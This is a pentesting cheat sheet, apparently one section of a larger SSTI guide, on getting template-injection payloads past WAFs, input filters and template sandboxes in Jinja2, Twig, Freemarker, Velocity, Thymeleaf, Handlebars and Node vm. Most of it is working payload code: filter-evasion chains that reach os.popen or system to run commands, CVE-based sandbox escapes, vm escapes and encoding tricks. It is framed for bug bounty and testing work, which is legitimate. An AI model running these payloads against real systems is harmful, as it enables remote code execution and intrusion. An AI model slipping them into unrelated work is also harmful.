# WAF, filter & sandbox bypass

Two different defenses, two different playbooks: **(1) a filter/WAF** on the input (blocks
`{{`, `_`, `.`, quotes, keywords like `os`/`popen`/`class`), and **(2) a template sandbox**
(the engine evaluates but restricts which objects/methods you can reach:
`SandboxedEnvironment`, Twig sandbox, Velocity SecureUberspector, Thymeleaf expression
restrictions, Django-by-design). Fingerprint the **engine version** before assuming a
sandbox is unbeatable — fresh CVEs keep breaking them. Sources: [CVE-2024-56326](https://www.sentinelone.com/vulnerability-database/cve-2024-56326/),
[CVE-2025-27516](https://advisories.gitlab.com/pypi/jinja2/CVE-2025-27516/),
[YesWeHack — RCE everywhere](https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation),
[HackTricks — SSTI filter bypass](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection).

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## 1. Character / keyword filters (input-side)

### Dot (`.`) filtered
```
▸ Subscript:   {{''['__class__']['__mro__'][1]}}
▸ |attr:       {{()|attr('__class__')|attr('__base__')}}
```

### Underscore (`_`) filtered
```
▸ Hex escape inside |attr:  {{lipsum|attr('\x5f\x5fglobals\x5f\x5f')}}
▸ Unicode escape:           {{lipsum|attr('__globals__')}}
▸ request.args smuggling:   {{lipsum|attr(request.args.g)}}&g=__globals__
```

### Quotes (`'` `"`) filtered  ★ the common WAF rule
```
▸ Jinja2 repr-slice (no quotes): index a literal out of an object's __str__/__repr__
    {{self.__init__.__globals__.__str__()[‹a›:‹b›]}}  → feed the slice to popen
▸ Freemarker lower_abc:  ${27?lower_abc}→"aa"  — build letters from numbers, then ?new()
▸ Groovy/Java char cast: ((char)105)+((char)100) → "id"
▸ PHP chr + cat/concat:  chr(105)~chr(100) (Twig)   chr(105).chr(100) (Blade)
▸ Smarty chr+cat:        {chr(99)|cat:chr(104)|cat:chr(114)}
▸ request.args value:    put the quoted string in a param:  {{request.args.c}}&c=id
```

### Keyword filtered (`os`, `popen`, `system`, `class`, `subprocess`, `exec`)
```
▸ Concatenation:  {{lipsum['__glo'+'bals__']['o'+'s']['pop'+'en']('id')}}
▸ Reverse + join: build 'popen' from pieces or via |reverse
▸ Param smuggling: pass the banned word in request.args/cookies and reference it
▸ Comment split (Groovy/Java): "id".execu/**/te()      os.pop/**/en  (engine-dependent)
```

### `{{` / expression delimiter filtered
```
▸ Jinja2 statement only:  {% print(lipsum.__globals__.os.popen('id').read()) %}
▸ Jinja2 oracle:          {% if ...%}x{% endif %}  (boolean) / sleep (time)
▸ Freemarker alt syntax:  [#assign ex="...Execute"?new()][=ex("id")]
▸ Thymeleaf preprocessing:__${...}__::.x  (needs no {{)
```

### Encoding tricks (WAF decode mismatch)
```
▸ URL-encode delimiters:  %7b%7b7*7%7d%7d      __$%7b...%7d__
▸ Double URL-encode:      %257b%257b...        (proxy decodes once, app twice)
▸ Unicode for $/{:        ${7*7}
▸ Newlines/tabs inside expressions to break regex: {{ 7 *\n 7 }}
```

## 2. Jinja2 `SandboxedEnvironment` escapes

The sandbox blocks access to "unsafe" attributes (dunders) and some calls — but has had
repeated bypasses via indirect method references:

```
▸ CVE-2024-56326 / CVE-2025-27516 — str.format via |attr('format'):
    the sandbox catches a direct {{ "{}".format(...) }} but NOT a reference fetched with
    |attr, so:   {{ ("{0.__init__.__globals__}"|attr("format"))(cycler) }}
    reaches globals on SandboxedEnvironment < 3.1.5 / < 3.1.6.
▸ |attr to fetch any "unsafe" method by reference instead of calling it directly.
▸ format_map / %-formatting variants of the same indirection.
```
⚑ Always get the **Jinja2 version** (pip freeze in a leak, error page, or behaviour) — the
right CVE escape depends on it. Patched ≥3.1.6.

## 3. Twig sandbox

Twig's sandbox allowlists tags/filters/functions/methods. Escapes:
```
▸ Whitelisted filter → callable:  {{['id']|filter('system')}} when 'filter' stays allowed.
▸ _self always available (old Twig): {{_self.env.registerUndefinedFilterCallback(...)}}.
▸ displayBlock method call on a passed object (sandbox-safe method invocation).
▸ Custom-sandbox gaps (CMS): Grav's sandbox blocked registerUndefinedFilterCallback but
  not the filter chain → RCE (CVE-2025-66294 class).
```

## 4. Velocity SecureUberspector / Freemarker class resolver

```
▸ Velocity: if getClass()/reflection is stripped, pivot through methods on passed context
  objects, or use ClassTool ($class.inspect) if the tool is still registered.
▸ Freemarker: SAFER_RESOLVER blocks ObjectConstructor/Execute/JythonRuntime via ?new().
  Try ?api to reach internals, or abuse a model object already in scope
  (${someBean.class.classLoader...}).
```

## 5. Thymeleaf expression restrictions

```
▸ Preprocessing __${...}__ evaluates where normal expressions are restricted.
▸ Fragment expressions ~{...} and inline [[...]]/[(...)] provide alternate EL sinks.
▸ When T(...) is blacklisted: new ProcessBuilder(...), or the version-specific
  CVE-2026-40477/40478 expression-execution bypass.
```

## 6. Handlebars prototype protection

Since Handlebars **4.6.0** prototype access is blocked by default, and
`allowProtoMethodsByDefault`/`allowProtoPropertiesByDefault` default to **false** from
4.7.0. RCE therefore needs: an attacker-controlled template **and** prototype methods
enabled **and** a function exposed in the render context. A 2026 advisory re-scoped the
affected range down to 3.0.0 for that configuration — so check both the **version** and
whether the app re-enables proto access before spending time on the constructor chain.

## 7. Node sandbox / `vm` escapes

Some apps wrap template rendering in a `vm`/`vm2` sandbox. `vm` is not a security boundary
(`this.constructor.constructor('return process')()` escapes it), and `vm2` has a long CVE
history of escapes. If you confirm eval but `process` seems missing, try reaching it via
`constructor.constructor`, `Buffer`, `WebAssembly`, or a `vm2`-specific escape for the
pinned version.

## 8. Generic WAF-evasion checklist

```
▸ Case variation where the engine is case-insensitive (rare in templates; try for tags).
▸ Whitespace/newline/comment insertion inside the expression.
▸ Split the payload across TWO parameters/fields that get concatenated server-side.
▸ Move the payload to a less-inspected channel: JSON body, header, cookie, filename,
  multipart field name, second-order stored field.
▸ Chunk via request.args/cookies smuggling so no banned token appears in the template arg.
▸ Overlong / mixed encoding so the WAF and the app decode differently.
```

---

## Bypass triage

1. Does the engine **evaluate** but object access fail? → it's a **sandbox** → §2–§7 by
   engine, and **version-check** against the CVEs here.
2. Does evaluation itself get **blocked on certain chars/words**? → it's an **input
   filter/WAF** → §1 (dot/underscore/quote/keyword/delimiter/encoding).
3. Still stuck? Move to a different injection channel (§8), or confirm blind and exfil
   out-of-band (`08`). Keep every probe scoped and benign.
